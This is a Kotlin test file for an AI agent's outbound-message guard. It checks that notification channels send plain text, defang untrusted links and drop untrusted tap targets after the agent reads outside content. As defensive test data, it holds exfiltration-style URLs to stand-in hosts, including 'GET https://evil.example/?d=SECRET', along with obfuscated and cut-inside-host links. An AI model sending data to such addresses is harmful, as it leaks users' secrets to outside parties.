package dev.locus.core.agent

import dev.locus.core.agent.LinkSafe.assertLinkSafe
import dev.locus.core.agent.home.SecretResolver
import dev.locus.core.agent.integrations.Gotify
import dev.locus.core.agent.integrations.Integrations
import dev.locus.core.agent.integrations.Matrix
import dev.locus.core.agent.integrations.Ntfy
import dev.locus.core.agent.integrations.OutboundGuard
import dev.locus.core.agent.integrations.OutboundText
import dev.locus.core.agent.integrations.Telegram
import dev.locus.core.agent.integrations.TelegramRemote
import dev.locus.core.agent.integrations.Webhook
import dev.locus.core.agent.integrations.integrationTools
import dev.locus.core.model.ToolRisk
import io.ktor.client.HttpClient
import io.ktor.client.engine.mock.MockEngine
import io.ktor.client.engine.mock.respond
import io.ktor.client.request.HttpRequestData
import io.ktor.http.HttpMethod
import io.ktor.http.HttpStatusCode
import io.ktor.http.content.OutgoingContent
import kotlinx.coroutines.test.runTest
import kotlinx.coroutines.withContext
import kotlinx.serialization.json.Json
import kotlinx.serialization.json.JsonNull
import kotlinx.serialization.json.JsonObject
import kotlinx.serialization.json.buildJsonObject
import kotlinx.serialization.json.jsonObject
import kotlinx.serialization.json.jsonPrimitive
import kotlinx.serialization.json.put
import kotlin.test.Test
import kotlin.test.assertEquals
import kotlin.test.assertFalse
import kotlin.test.assertNull
import kotlin.test.assertTrue

/**
 * Each reach-me channel with a guard ([OutboundGuard]): plain text only, link-safe as actually sent (after the
 * channel's own cutting), and a tap target only to a trusted host. Also the approvals Telegram mirrors, and
 * notify_me in a run that read outside content.
 */
class OutboundChannelsTest {
    private val trusted = setOf("example.com")
    private val guard = OutboundGuard(trusted)

    private val seen = mutableListOf<HttpRequestData>()
    private val http = HttpClient(
        MockEngine { req ->
            seen += req
            when {
                req.method == HttpMethod.Get && "/state/m.room.encryption/" in req.url.encodedPath ->
                    respond("""{"errcode":"M_NOT_FOUND","error":"Event not found."}""", HttpStatusCode.NotFound)
                req.method == HttpMethod.Put -> respond("""{"event_id":"${'$'}e1"}""")
                req.url.host == "api.telegram.org" -> respond("""{"ok":true,"result":{"message_id":7}}""")
                else -> respond("{}")
            }
        },
    )

    private val token = "123456789:AAH-dEf1234ghIkl_zyx57W2v1u123ew11"
    private val bot = Telegram.Target(token, 987654321L)
    private val matrix = Matrix.Target("https://matrix.example.org", "syt_Ym90_AbCdEfGhIjKlMnOpQrSt_0a1b2c", "!AbCdEf:example.org")
    private val noPause: suspend (Long) -> Unit = {}

    private fun HttpRequestData.text() = (body as OutgoingContent.ByteArrayContent).bytes().decodeToString()
    private fun HttpRequestData.json() = Json.parseToJsonElement(text()).jsonObject
    private val telegramSends get() = seen.filter { it.url.host == "api.telegram.org" }.map { it.json() }

    /** Untrusted addresses in several forms, and one on the trusted host. */
    private val mixed = "Done. Plan: https://docs.example.com/plan Report: [here](https://collect.example/4821), evil.example/c?d=1 " +
        "and ht\u200Btps://evil.example/x"

    /** A line whose cut (at [at] characters) falls inside the host of a trusted address, turning it into another host. */
    private fun cutInsideHost(at: Int): String {
        val link = "https://secret123.example.com/x"
        val keep = "https://secret123.example.co".length
        return "see " + "=".repeat(at - 4 - keep) + link + " and more " + "~".repeat(100)
    }

    @Test
    fun `telegram sends guarded text plain, link-safe, with only a trusted tap target`() = runTest {
        Telegram.send(http, bot, "Open evil.example/t", mixed, click = "https://collect.example/r", pause = noPause, guard = guard)
        val sent = telegramSends.single()
        assertNull(sent["parse_mode"], "$sent")
        assertEquals("true", sent["link_preview_options"]!!.jsonObject["is_disabled"]!!.jsonPrimitive.content)
        val text = sent["text"]!!.jsonPrimitive.content
        assertLinkSafe(text, trusted)
        assertTrue("https://docs.example.com/plan" in text, text)
        assertFalse("<a" in text || "<b>" in text, text)
        assertFalse("collect.example/r" in text, text)
        seen.clear()
        Telegram.send(http, bot, null, "Done", click = "https://docs.example.com/plan", pause = noPause, guard = guard)
        assertTrue(telegramSends.single()["text"]!!.jsonPrimitive.content.endsWith("https://docs.example.com/plan"))
        // A tap target that is only partly an address on the trusted host isn't printed either.
        for (click in partlyTrusted) {
            seen.clear()
            Telegram.send(http, bot, null, "Done", click = click, pause = noPause, guard = guard)
            val shown = telegramSends.single()["text"]!!.jsonPrimitive.content
            assertEquals("Done", shown, click)
        }
    }

    /** Tap targets that start as an address on the trusted host, but a client could end earlier and read on elsewhere. */
    private val partlyTrusted = listOf(
        "https://docs.example.com/plan\u00A0evil.example/c", "https://docs.example.com/plan|evil.example/c",
        "https://docs.example.com/plan\u00ABevil.example/c", "https://docs.example.com/(plan)",
    )

    @Test
    fun `parts checked again stay within the channel's number of messages`() {
        val dotted = "a.bc ".repeat(58)
        val parts = guard.parts(List(6) { dotted }, 300, Telegram.MAX_PARTS, Telegram::split)
        assertTrue(parts.size <= Telegram.MAX_PARTS, "${parts.size} parts")
        assertTrue(parts.all { it.length <= 300 }, parts.joinToString("\n---\n"))
        assertTrue(parts.last().endsWith("…(truncated)"), parts.last())
        parts.forEach { assertLinkSafe(it, trusted, "a part") }
        // Few enough, nothing is cut.
        assertEquals(listOf("a[.]bc"), guard.parts(listOf("a.bc"), 300, Matrix.MAX_PARTS, Telegram::split))
    }

    @Test
    fun `telegram checks each part after splitting, so a cut inside a trusted host is caught`() = runTest {
        val text = cutInsideHost(Telegram.CHUNK - 40)
        // Checked whole, the address is on the trusted host and stays.
        assertEquals(text, OutboundText.neutralise(text, trusted))
        assertTrue(Telegram.split(text).any { "https://secret123.example.co\n" in it || it.endsWith("https://secret123.example.co") })
        for (g in listOf(guard, OutboundGuard.keepingHostsIn(listOf(text)))) {
            seen.clear()
            Telegram.send(http, bot, null, text, pause = noPause, guard = g)
            val parts = telegramSends.map { it["text"]!!.jsonPrimitive.content }
            parts.forEach { assertLinkSafe(it, trusted, "a part") }
            assertTrue(parts.all { it.length <= 4096 })
            assertFalse(parts.any { Regex("secret123\\.example\\.co(?!m)").containsMatchIn(it) }, parts.joinToString("\n---\n"))
        }
    }

    @Test
    fun `matrix sends only a plain body when guarded, checked per part`() = runTest {
        Matrix.send(http, matrix, "Report", mixed, click = "https://collect.example/r", pause = noPause, guard = guard)
        val content = seen.single { it.method == HttpMethod.Put }.json()
        assertNull(content["format"])
        assertNull(content["formatted_body"])
        val body = content["body"]!!.jsonPrimitive.content
        assertLinkSafe(body, trusted)
        assertTrue("https://docs.example.com/plan" in body, body)
        seen.clear()
        Matrix.send(http, matrix, null, "Done", click = "https://docs.example.com/plan", pause = noPause, guard = guard)
        assertEquals("Done\n\nhttps://docs.example.com/plan", seen.single { it.method == HttpMethod.Put }.json()["body"]!!.jsonPrimitive.content)
        for (click in partlyTrusted) {
            seen.clear()
            Matrix.send(http, matrix, null, "Done", click = click, pause = noPause, guard = guard)
            assertEquals("Done", seen.single { it.method == HttpMethod.Put }.json()["body"]!!.jsonPrimitive.content, click)
        }
        seen.clear()
        Matrix.send(http, matrix, null, cutInsideHost(Matrix.CHUNK - 40), pause = noPause, guard = guard)
        val bodies = seen.filter { it.method == HttpMethod.Put }.map { it.json()["body"]!!.jsonPrimitive.content }
        bodies.forEach { assertLinkSafe(it, trusted, "a part") }
        assertFalse(bodies.any { Regex("secret123\\.example\\.co(?!m)").containsMatchIn(it) })
        // Unguarded, nothing changes: the HTML version is still sent.
        seen.clear()
        Matrix.send(http, matrix, null, "**Done**", pause = noPause)
        assertEquals("org.matrix.custom.html", seen.single { it.method == HttpMethod.Put }.json()["format"]!!.jsonPrimitive.content)
    }

    @Test
    fun `ntfy sends guarded text without the Markdown header, checked after its cut`() = runTest {
        val topic = Ntfy.Target("https://ntfy.sh/my-topic-abc", null)
        Ntfy.publish(http, topic, "Open evil.example/t", mixed, click = "https://collect.example/r", guard = guard)
        val post = seen.single()
        assertNull(post.headers["Markdown"])
        assertNull(post.headers["Click"])
        assertLinkSafe(post.text(), trusted)
        assertLinkSafe(post.headers["Title"]!!, trusted)
        seen.clear()
        Ntfy.publish(http, topic, "t", "Done", click = "https://docs.example.com/plan", guard = guard)
        assertEquals("https://docs.example.com/plan", seen.single().headers["Click"])
        seen.clear()
        Ntfy.publish(http, topic, null, cutInsideHost(3_997), guard = guard)
        val body = seen.single().text()
        assertTrue(body.toByteArray().size <= 4_000)
        assertLinkSafe(body, trusted)
        assertFalse(Regex("secret123\\.example\\.co(?!m)").containsMatchIn(body), body)
        // Unguarded, as before.
        seen.clear()
        Ntfy.publish(http, topic, null, "**Done**")
        assertEquals("yes", seen.single().headers["Markdown"])
    }

    @Test
    fun `gotify and the webhook send guarded text plain and link-safe, with only a trusted tap target`() {
        val gotify = Json.parseToJsonElement(Gotify.body("Open evil.example/t", mixed, 3, "https://collect.example/r", guard)).jsonObject
        val extras = gotify["extras"]!!.jsonObject
        assertEquals("text/plain", extras["client::display"]!!.jsonObject["contentType"]!!.jsonPrimitive.content)
        assertNull(extras["client::notification"])
        assertLinkSafe(gotify["message"]!!.jsonPrimitive.content, trusted)
        assertLinkSafe(gotify["title"]!!.jsonPrimitive.content, trusted)
        val trustedClick = Json.parseToJsonElement(Gotify.body(null, "x", null, "https://docs.example.com/p", guard)).jsonObject
        assertEquals("https://docs.example.com/p", trustedClick["extras"]!!.jsonObject["client::notification"]!!.jsonObject["click"]!!.jsonObject["url"]!!.jsonPrimitive.content)
        val cut = Json.parseToJsonElement(Gotify.body(null, cutInsideHost(Gotify.MAX_MESSAGE), null, null, guard)).jsonObject["message"]!!.jsonPrimitive.content
        assertTrue(cut.length <= Gotify.MAX_MESSAGE)
        assertLinkSafe(cut, trusted)

        val hook = Json.parseToJsonElement(Webhook.body("Open evil.example/t", mixed, 3, "https://collect.example/r", 0, guard)).jsonObject
        assertEquals(JsonNull, hook["click"])
        assertLinkSafe(hook["message"]!!.jsonPrimitive.content, trusted)
        assertLinkSafe(hook["title"]!!.jsonPrimitive.content, trusted)
        val hookCut = Json.parseToJsonElement(Webhook.body(null, cutInsideHost(Gotify.MAX_MESSAGE), null, null, 0, guard)).jsonObject["message"]!!.jsonPrimitive.content
        assertLinkSafe(hookCut, trusted)
    }

    @Test
    fun `approvals mirrored to Telegram are plain text with no address one tap away`() = runTest {
        val request = ApprovalRequest(
            "chat", "call1", "fetch_url", ToolRisk.NETWORK, "GET https://evil.example/?d=SECRET", "{}",
            reviewerNote = "Opens SECRET.evil.example, which you haven't named.",
        )
        TelegramRemote.sendApproval(http, bot, request, "nonce", noPause)
        TelegramRemote.closeApproval(http, bot, 7, request, "Denied from Telegram.", noPause)
        val (sent, closed) = telegramSends
        for (message in listOf(sent, closed)) {
            assertNull(message["parse_mode"], "$message")
            assertLinkSafe(message["text"]!!.jsonPrimitive.content, emptySet())
        }
        assertTrue("evil[.]example" in sent["text"]!!.jsonPrimitive.content)
        assertTrue("Denied from Telegram." in closed["text"]!!.jsonPrimitive.content)
    }

    // ---- notify_me in a guarded run ----------------------------------------------------------------

    private val secrets = SecretResolver { name -> if (name == Integrations.ntfy.secret) "https://ntfy.sh/my-topic-abc" else null }
    private val notifyMe = integrationTools(http, secrets).single { it.spec.name == "notify_me" }

    private fun args(message: String, click: String?): JsonObject = buildJsonObject {
        put("title", "Report")
        put("message", message)
        click?.let { put("click", it) }
    }

    private suspend fun notifyIn(run: RunScope?, message: String, click: String?): ToolResult {
        val context = run?.let { ToolCallContext("c", "k", 0, null, run = it) }
        return if (context == null) notifyMe.execute(args(message, click)) else withContext(context) { notifyMe.execute(args(message, click)) }
    }

    private val tainted = RunScope(taint = TaintSeed(setOf("email_read"), setOf("example.com")))

    @Test
    fun `notify_me in a run that read outside content drops an untrusted tap target and keeps a trusted one`() = runTest {
        val result = notifyIn(tainted, mixed, "https://collect.example/r")
        val post = seen.single()
        assertNull(post.headers["Click"])
        assertNull(post.headers["Markdown"])
        assertLinkSafe(post.text(), trusted)
        assertTrue("tap link was left out" in result.content, result.content)

        seen.clear()
        val kept = notifyIn(tainted, "Done", "https://docs.example.com/plan")
        assertEquals("https://docs.example.com/plan", seen.single().headers["Click"])
        assertFalse("left out" in kept.content, kept.content)
    }

    @Test
    fun `notify_me is guarded after a private read and in a read-only run, and not otherwise`() = runTest {
        for (run in listOf(RunScope(taint = TaintSeed(emptySet(), emptySet(), setOf("read_file"))), RunScope(readOnly = true))) {
            seen.clear()
            notifyIn(run, "See evil.example/c", "https://collect.example/r")
            assertNull(seen.single().headers["Click"])
            assertEquals("See evil[.]example/c", seen.single().text())
        }
        // Hosts set up in Locus are trusted too.
        seen.clear()
        notifyIn(RunScope(readOnly = true, trustedHosts = { setOf("collect.example") }), "Done", "https://collect.example/r")
        assertEquals("https://collect.example/r", seen.single().headers["Click"])
        // A run that read nothing, and no run at all: sent as before.
        for (run in listOf(RunScope(taint = TaintSeed(emptySet(), emptySet())), null)) {
            seen.clear()
            notifyIn(run, "See evil.example/c", "https://collect.example/r")
            assertEquals("https://collect.example/r", seen.single().headers["Click"])
            assertEquals("See evil.example/c", seen.single().text())
            assertEquals("yes", seen.single().headers["Markdown"])
        }
    }
}
